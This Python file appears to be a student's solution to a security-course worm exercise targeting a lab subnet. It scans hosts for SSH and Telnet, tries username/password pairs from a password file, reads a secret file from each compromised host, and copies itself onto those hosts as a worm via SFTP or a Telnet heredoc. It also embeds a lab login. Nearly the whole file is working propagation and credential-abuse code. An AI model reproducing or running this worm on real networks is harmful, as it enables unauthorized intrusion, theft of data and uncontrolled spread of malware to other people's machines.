import socket
import paramiko
import telnetlib
import time
import os


#prerequisites for vulnerable_machines:
def check_open_port(ip, port, timeout=2):
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
            sock.settimeout(timeout)
            result = sock.connect_ex((ip, port))
            return result == 0
    except:
        return False

def is_ssh_service(ip, timeout=5):
    try:
        ssh = paramiko.SSHClient()
        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        ssh.connect(ip, port=22, username='invalid_user', password='invalid_pass', 
                   timeout=timeout, allow_agent=False, look_for_keys=False)
        ssh.close()
        return True    
    except (paramiko.ssh_exception.SSHException, 
            paramiko.ssh_exception.AuthenticationException,
            socket.timeout,
            ConnectionRefusedError):
        return True
    except:
        return False

def is_telnet_service(ip, timeout=5):
        try:
            tn = telnetlib.Telnet(ip, port=23, timeout=timeout)
            try:
                initial_data = tn.read_until(b"\n", timeout=2)
                telnet_indicators = [b"login:", b"Login:", b"username:", b"Username:"]
                if any(indicator in initial_data.lower() for indicator in telnet_indicators):
                    tn.close()
                    return True
            except:
                pass
            tn.close()
            return True
        except:
            return False

def check_machine(ip):
    results = {'ip': ip, 'ssh': False, 'telnet': False}
    
    # Check SSH
    if check_open_port(ip, 22):
        if is_ssh_service(ip):
            results['ssh'] = True
    
    # Check Telnet
    if check_open_port(ip, 23):
        if is_telnet_service(ip):
            results['telnet'] = True
    
    return results

def find_vulnerable_machine_test(given_ip):
    ssh_ips = []
    telnet_ips = []

    result = check_machine(given_ip)
    if result['ssh']:
        ssh_ips.append(given_ip)
    if result['telnet']:
        telnet_ips.append(given_ip)

    print("SSH IPS: " + str(len(ssh_ips)))
    print("TELNET IPS: " + str(len(telnet_ips)))

    with open('open_ssh.log', 'w+') as ssh_f:
        for ips in ssh_ips:
            print(ips)
            ssh_f.write(ips + '\n')
    
    with open('open_telnet.log', 'w+') as telnet_f:
        for ips in telnet_ips:
            print(ips)
            telnet_f.write(ips + '\n')

def find_vulnerable_machines():
    ips = [f"10.13.4.{i}" for i in range(1, 255)]
    
    ssh_ips = []
    telnet_ips = []
    
    for ip in ips:
        result = check_machine(ip)
        if result['ssh']:
            ssh_ips.append(ip)
        if result['telnet']:
            telnet_ips.append(ip)

    print("SSH IPS: " + str(len(ssh_ips)))
    print("TELNET IPS: " + str(len(telnet_ips)))

    with open('open_ssh.log', 'w') as ssh_f:
        for ips in ssh_ips:
            print(ips)
            ssh_f.write(ips + '\n')
    
    with open('open_telnet.log', 'w') as telnet_f:
        for ips in telnet_ips:
            print(ips)
            telnet_f.write(ips + '\n')

def ssh_authentication(host_ip, username, password, timeout=5):
    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        ssh.connect(host_ip, port=22, username=username, password=password, 
                timeout=timeout, allow_agent=False, look_for_keys=False)
        return True
    except paramiko.AuthenticationException:
        #print(f"Authentication failed for {hostname}")
        return False
    except paramiko.SSHException as e:
        #print(f"SSH error for {hostname}: {e}")
        return False
    except socket.timeout:
        #print(f"Connection to {hostname} timed out.")
        return False
    except Exception as e:
        #print(f"An unexpected error occurred for {hostname}: {e}")
        return False
    finally:
        ssh.close()   

def telnet_authentication(host_ip, username, password, timeout=5):
    telnet_connection = telnetlib.Telnet(host_ip, 23, timeout)
    try:
        telnet_connection.read_until(b"Username:", timeout)
        telnet_connection.write(username.encode('ascii') + b"\n")
         
        telnet_connection.read_until(b"Password:", timeout)
        telnet_connection.write(password.encode('ascii') + b"\n")
        
        time.sleep(1)

        result = telnet_connection.read_very_eager()
        
        if b"$" in result:
            return True
        elif b"Login incorrect" in result or b"Authentication failed" in result or b"Login invalid" in result:
            return False
        else:
            telnet_connection.write(b"\n")
            time.sleep(1)
            fresh_result = telnet_connection.read_very_eager()
            return b"$" in fresh_result
            
    except Exception as e:
        return False
    finally:
        telnet_connection.close()

def extract_and_infect():

    ssh_account_file = open("ssh_accounts.log")
    telnet_account_file = open("telnet_accounts.log")

    ssh_read = ssh_account_file.read()
    ssh_list = ssh_read.splitlines()

    telnet_read = telnet_account_file.read()
    telnet_list = telnet_read.splitlines()
    
    current_directory = os.getcwd()
    current_file = os.path.basename(__file__)
    current_file_path = os.path.abspath(__file__)
    
    current_script = []

    with open(current_file_path, 'r') as reading_current_file:
        current_script = reading_current_file.readlines()

    extracted_list = []

    for line in ssh_list:
        account_credentials = line.split(",")  
        account_ip = account_credentials[0]
        account_username = account_credentials[1]
        account_password = account_credentials[2]

        print(account_credentials)

        try:
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            ssh.connect(account_ip, port=22, username=account_username, password=account_password, 
                    timeout=5, allow_agent=False, look_for_keys=False)
            
            sftp = ssh.open_sftp()
            
            try:
                with sftp.open('Q2secret', 'r') as remote_file:
                    secret_contents = remote_file.read().decode('utf-8').strip()
                    print(secret_contents)
            except:
                secret_contents = "SECRET_NOT_FOUND"
            
            extracted_line = f"{account_ip},{account_username},{secret_contents}"
            extracted_list.append(extracted_line)
       
            sftp.put(current_file_path, "Q2worm.py")

            sftp.close()
            ssh.close()
            
        except Exception as e:
            print(f"SSH failed for {account_ip}: {e}")
            continue

    for line in telnet_list:
        account_credentials = line.split(",")  
        account_ip = account_credentials[0]
        account_username = account_credentials[1]
        account_password = account_credentials[2]

        print(account_credentials)

        try:
            telnet_connection = telnetlib.Telnet(str(account_ip), 23, 5)
            
            telnet_connection.read_until(b"Username:", 5)
            telnet_connection.write(account_username.encode('ascii') + b"\n")
            telnet_connection.read_until(b"Password:", 5)
            telnet_connection.write(account_password.encode('ascii') + b"\n")
            
            time.sleep(2)
            
            initial_output = telnet_connection.read_very_eager().decode('ascii')
            if '$' not in initial_output and '#' not in initial_output:
                print(f"Telnet login failed for {account_ip}")
                telnet_connection.close()
                continue

            telnet_connection.write(b"cat Q2secret\n")
            time.sleep(2)
            output = telnet_connection.read_very_eager().decode('ascii')
            
            secret_contents = "SECRET_NOT_FOUND"
            lines = output.split('\n')
            
            for i, line_text in enumerate(lines):
                line_text = line_text.strip()
                if line_text and 'cat Q2secret' not in line_text:
                    secret_contents = line_text
                    print(f"Found secret: {secret_contents}")
                    break
            
            if secret_contents == "SECRET_NOT_FOUND":
                unique_prompt = f"UNIQUE_PROMPT_{account_ip.replace('.', '')}"
                telnet_connection.write(f"cat Q2secret && echo {unique_prompt}\n".encode())
                time.sleep(2)
                output2 = telnet_connection.read_very_eager().decode('ascii')
                
                if unique_prompt in output2:
                    secret_part = output2.split(unique_prompt)[0]
                    lines2 = secret_part.split('\n')
                    for line_text in lines2:
                        line_text = line_text.strip()
                        if line_text and 'cat Q2secret' not in line_text and unique_prompt not in line_text:
                            secret_contents = line_text
                            print(f"Found secret (method 2): {secret_contents}")
                            break
            
            extracted_line = f"{account_ip},{account_username},{secret_contents}"
            extracted_list.append(extracted_line)

            # Transfer worm file with established telnet connection
            telnet_connection.write(b"cat > Q2worm.py << 'EOF'\n")
            
            for line_text in current_script:
                telnet_connection.write(line_text.encode())
                time.sleep(0.05) 
            
            telnet_connection.write(b"EOF\n")
            time.sleep(1)
            
            telnet_connection.write(b"ls -la Q2worm.py\n")
            time.sleep(1)

            telnet_connection.close()
            
        except Exception as e:
            print(f"Telnet failed for {account_ip}: {e}")
            continue
    
    print(extracted_list)

    with open("extracted_secrets.csv", "w+") as csv_file:
        for line in extracted_list:
            csv_file.write(line + "\n")

if __name__ == "__main__":

    q2pwd_dict = {}
    passfile_open = open("Q2pwd")
    passfile_read = passfile_open.read()
    passfile_list = passfile_read.splitlines()

    for lines in passfile_list:
        username, password = lines.split(" ")
        q2pwd_dict[username] = password
    
    #testing lines in main:
    #find_vulnerable_machines()
    #find_vulnerable_accounts(q2pwd_dict)
    #print(str(telnet_authentication("10.13.4.4", "cse", "cse3140")))
    #find_vulnerable_accounts(q2pwd_dict)
    extract_and_infect()
    print("done!")

